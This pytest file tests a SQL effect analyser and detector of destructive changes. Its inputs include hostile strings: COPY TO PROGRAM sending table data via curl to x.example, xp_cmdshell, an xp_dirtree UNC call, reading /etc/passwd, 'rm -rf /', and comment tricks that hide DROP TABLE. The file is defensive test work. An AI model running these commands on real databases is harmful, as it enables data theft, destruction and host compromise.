import time

import detect_sets as sets
import pytest

from pharos_server.detect.base import Part
from pharos_server.detect.sql import DETECTORS, analyse


def effects(report):
    """Write effects short: type, value, and the certainty when it is not exact."""
    return {
        " ".join(
            filter(
                None,
                (
                    one["type"],
                    one["target"]["value"] or "?",
                    "" if one["certainty"] == "exact" else one["certainty"],
                ),
            )
        )
        for one in report.effects
    }


READ = {"read database"}


@pytest.mark.parametrize(
    ("text", "wanted"),
    [
        ("SELECT * FROM hr.Pay p JOIN staff s ON p.i = s.i", {"read hr.pay", "read staff"}),
        ('SELECT * FROM "HR"."Pay"', {"read hr.pay"}),
        ("SELECT 1", READ),
        ("INSERT INTO a SELECT * FROM b", {"write a", "read b"}),
        ("INSERT INTO a (x) VALUES (1)", {"write a"}),
        ("UPDATE a SET x = 1 WHERE i = 2", {"write a"}),
        ("UPDATE a SET x = b.y FROM b WHERE a.i = b.i", {"write a", "read b"}),
        ("DELETE FROM a WHERE i IN (SELECT i FROM b)", {"delete a", "read b"}),
        ("DELETE a FROM a JOIN b ON a.i = b.i WHERE b.x = 1", {"delete a", "read b"}),
        ("WITH d AS (DELETE FROM t WHERE i = 1 RETURNING *) SELECT * FROM d", {"delete t"}),
        ("WITH pay AS (SELECT * FROM pay) SELECT * FROM pay", {"read pay"}),
        ("WITH a AS (SELECT * FROM b), b AS (SELECT 1) SELECT * FROM a", {"read b"}),
        ("SELECT * FROM (WITH pay AS (SELECT 1) SELECT * FROM pay) JOIN pay", {"read pay"}),
        ("SELECT a FROM t; DROP TABLE x; -- c", {"read t", "delete x"}),
        ("TRUNCATE TABLE a, b", {"delete a", "delete b"}),
        ("CREATE TABLE a AS SELECT * FROM b", {"write a", "read b"}),
        ("ALTER TABLE t ADD COLUMN c int", {"write t"}),
        ("ALTER TABLE t DROP COLUMN c", {"write t", "delete t"}),
        ("SELECT * INTO new FROM old", {"write new", "read old"}),
        (
            "MERGE INTO a USING b ON a.i = b.i WHEN MATCHED THEN DELETE "
            "WHEN NOT MATCHED THEN INSERT (i) VALUES (1)",
            {"write a", "delete a", "read b"},
        ),
        ("REPLACE INTO a VALUES (1)", {"write a", "delete a partial"}),
        ("GRANT ALL ON t TO bob", {"change_permissions t"}),
        ("CREATE USER bob PASSWORD 'x'", {"change_permissions bob"}),
        ("ALTER ROLE bob SUPERUSER", {"change_permissions bob"}),
        ("COPY t FROM '/data/in.csv'", {"read /data/in.csv", "write t"}),
        ("COPY (SELECT * FROM t) TO '/data/x' WITH CSV", {"write /data/x", "read t"}),
        ("COPY t TO PROGRAM 'curl -d @- x.example'", {"execute curl partial", "read t"}),
        ("COPY INTO 's3://b.example/x' FROM t", {"send_external b.example", "read t"}),
        ("SELECT * FROM t INTO OUTFILE '/data/x'", {"write /data/x", "read t"}),
        ("LOAD DATA LOCAL INFILE '/data/x' INTO TABLE t", {"read /data/x", "write t"}),
        ("SELECT LOAD_FILE('/etc/passwd')", {"read /etc/passwd"}),
        ("SELECT pg_read_file(concat('/etc', x))", {"read ? partial"}),
        ("SELECT my_function(a) FROM t", {"read t partial"}),
        (
            "SELECT * FROM dblink('host=x.example', 'select 1') AS t(a int)",
            {"send_external x.example", "read database"},
        ),
        ("EXEC xp_cmdshell 'dir'", {"execute xp_cmdshell partial"}),
        (
            "EXEC master..xp_dirtree '\\\\x.example\\a'",
            {"execute master.xp_dirtree partial", "send_external x.example partial"},
        ),
        ("SELECT TOP 5 * FROM [dbo].[Pay]", {"read dbo.pay"}),
        ("CALL p(1)", {"execute p partial"}),
        (
            "DO $$ BEGIN DELETE FROM t; END $$",
            {"execute block partial", "delete t partial"},
        ),
        (
            "CREATE FUNCTION f() RETURNS int AS $$ DELETE FROM t $$ LANGUAGE sql",
            {"change_persistence f partial", "delete t partial"},
        ),
        (
            "CREATE EVENT e ON SCHEDULE EVERY 1 DAY DO DELETE FROM t",
            {"change_persistence e partial"},
        ),
        ("EXPLAIN DELETE FROM t", {"read t"}),
        ("EXPLAIN ANALYZE DELETE FROM t", {"delete t"}),
        ("EXPLAIN (ANALYZE, BUFFERS) DELETE FROM t", {"delete t"}),
        ("SHOW TABLES", {"read database partial"}),
        ("BEGIN; UPDATE t SET a = 1 WHERE i = 1; COMMIT;", {"write t"}),
        ("ATTACH DATABASE 'a.db' AS b", {"write a.db"}),
        ("EXECUTE IMMEDIATE 'DROP TABLE t'", {"delete t"}),
        ("SELECT * FROM 'a/b.parquet'", {"read a/b.parquet"}),
        ("SELECT * FROM read_csv('https://x.example/a.csv')", {"fetch_external x.example"}),
        ("\\! rm -rf /\nSELECT 1", {"execute rm partial", "read database"}),
        (".tables", {"read database"}),
        (
            "MERGE INTO a USING b ON a.i = b.i WHEN MATCHED THEN UPDATE SET x = 1",
            {"write a", "read b"},
        ),
        ("SELECT query_to_xml('DELETE FROM t WHERE i = 1', true)", {"delete t"}),
        ("SET ROLE admin", {"change_permissions settings partial", "read database partial"}),
        ("SELECT setval('s', 1)", {"write s partial"}),
        ("", set()),
        ("-- only a comment", READ),
    ],
)
def test_effects(text, wanted):
    report = analyse(text)
    assert effects(report) == wanted
    assert report.complete


@pytest.mark.parametrize(
    "text",
    [
        "hello",
        "SELECT FROM WHERE (",
        "SELECT * FROM t; this is no statement at all",
        "EXECUTE IMMEDIATE 'DROP ' || x",
        "EXEC (@sql)",
        "EXEC sp_executesql @sql",
        ".something new",
        "SELECT " + "(" * 100 + "1" + ")" * 100,
        "SELECT 1;" * 1001,
        "SELECT '" + "x" * 70_000 + "'",
    ],
    ids=range(10),
)
def test_what_cannot_be_read_is_never_silent(text):
    report = analyse(text)
    assert not report.complete
    assert "execute ? unknown" in effects(report)


def test_a_broken_statement_does_not_hide_the_others():
    report = analyse("SELECT * FROM a; DELETE FROM b WHERE FROM; DROP TABLE c")
    assert {"read a", "delete c", "execute ? unknown"} <= effects(report)
    assert any("cannot be read" in one.note for one in report.found)


@pytest.mark.parametrize(
    ("text", "severity"),
    [
        ("DELETE FROM t", "high"),
        ("UPDATE t SET a = 1", "high"),
        ("DELETE FROM t WHERE 1 = 1", "high"),
        ("DELETE FROM t WHERE i = 5 OR 'a' = 'a'", "high"),
        ("DELETE FROM t WHERE TRUE", "high"),
        ("DELETE FROM t WHERE NOT 1 = 2", "high"),
        ("DELETE FROM t WHERE i = i", "high"),
        ("DELETE FROM t WHERE name LIKE '%'", "high"),
        ("DELETE FROM t WHERE i IS NOT NULL", "high"),
        ("DELETE FROM t LIMIT 5", "medium"),
        ("DROP TABLE t", "high"),
        ("DROP DATABASE prod", "critical"),
        ("TRUNCATE t", "high"),
        ("ALTER TABLE t DROP COLUMN c", "high"),
        ("DELETE FROM t WHERE i = 5", None),
        ("DELETE FROM t WHERE 1 = 2", None),
        ("DELETE FROM t WHERE i = 5 AND 1 = 1", None),
        ("DELETE FROM a USING b WHERE a.i = b.i", None),
        ("DROP INDEX i", None),
        ("SELECT * FROM t", None),
    ],
)
def test_changes_without_a_filter(text, severity):
    found = [one.severity for one in analyse(text).found if one.category == "destructive"]
    assert found == ([severity] if severity else [])


# One database reads the second statement as code, another as a text or a comment.
@pytest.mark.parametrize(
    "text",
    [
        "SELECT 1 /*!50000 ; DROP TABLE t */",
        "SELECT 1 /*! ; DROP TABLE t */",
        "SELECT 'a\\'; DROP TABLE t; --'",
        "SELECT 1 /* /* */ ; DROP TABLE t; -- */",
        "SELECT 1 # ; \n ; DROP TABLE t",
        "SELECT $$ ; DROP TABLE t; --$$",
        "SELECT 1;\nGO\nDROP TABLE t",
    ],
)
def test_the_worst_reading_counts(text):
    assert any(one.startswith("delete t") for one in effects(analyse(text))), text


def test_places_count_code_points():
    text = "SELECT 'é😀' FROM a; DROP TABLE t"
    (found,) = analyse(text).found
    assert text[found.start : found.start + found.length] == "DROP TABLE t"


def test_notes_and_programs_hold_no_values():
    word = "hunter" + "2"
    report = analyse("COPY t TO PROGRAM 'curl -u X x'; DELETE FROM t WHERE 'X'".replace("X", word))
    assert word not in str(report)


@pytest.mark.parametrize(
    "text",
    [
        "SELECT * FROM (" * 60 + "SELECT 1" + ")" * 60,
        "INSERT INTO t VALUES " + ",".join(["(1,'abc',2)"] * 5000),  # noqa: S608
        "SELECT a FROM b WHERE c = 1;" * 990,
        "WITH a AS (SELECT 1) " * 2000,
        "SELECT " + "NOT " * 15_000 + "1",
        "SELECT " + "a." * 15_000 + "b",
        "SELECT " + "-" * 30_000 + "1",
        "/*! " * 10_000 + "*/" * 5_000,
        "BEGIN " * 10_000,
        "(" * 60_000,
        "'" * 60_001,
        "SELECT " + " AND ".join(["1=1"] * 8000),
        "EXEC '" * 10_000,
        "\\" * 60_000,
        "\\i a\n" * 15_000,
        "\0" * 10_000,
        "\ud800 SELECT",
    ],
    ids=range(17),
)
def test_huge_and_deep_texts_end(text):
    begin = time.perf_counter()
    analyse(text)
    assert time.perf_counter() - begin < 8  # a busy machine. The process has its own limit


def test_the_detector():
    (one,) = DETECTORS
    assert one.look(Part("/x", "sql", "SELECT 1")).complete


def test_the_parser_logs_no_content(caplog):
    analyse("ALTER USER sam WITH PASSWORD 'x'")
    assert not caplog.records


@pytest.mark.parametrize("example", sets.SQL_HELD_OUT, ids=lambda one: one[0])
def test_examples_that_were_held_out(example):
    _, text, wanted = example
    report = analyse(text)
    assert report.complete
    if wanted is None:
        assert all(one["type"] in ("read", "fetch_external") for one in report.effects)
        assert not report.found
    else:
        assert {one for one in wanted if one != "!"} <= {
            one.removesuffix(" partial") for one in effects(report)
        }
        if "!" in wanted:
            assert any(one.category == "destructive" for one in report.found)
